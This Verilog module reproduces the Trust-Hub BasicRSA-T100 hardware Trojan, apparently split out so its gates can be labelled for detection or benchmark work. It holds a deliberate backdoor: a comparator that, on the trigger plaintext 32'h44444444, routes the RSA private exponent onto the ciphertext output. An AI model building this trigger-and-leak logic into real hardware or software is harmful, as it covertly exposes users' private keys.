// BasicRSA-T100 Trojan (Trust-Hub rsacypher.vhd, process mngcount): when the plaintext is 32'h44444444 the
// private exponent inExp is latched into 'cypher' instead of the ciphertext. Moved into its own module only so
// its gates can be labelled; the logic is unchanged (32-bit comparator + 32-bit 2:1 mux).
module Trojan (input ds, reset, input [31:0] indata, inExp, tempout, output [31:0] exp_o, cyph_o);
  assign exp_o  = inExp;
  assign cyph_o = (indata == 32'h44444444) ? inExp : tempout;
endmodule
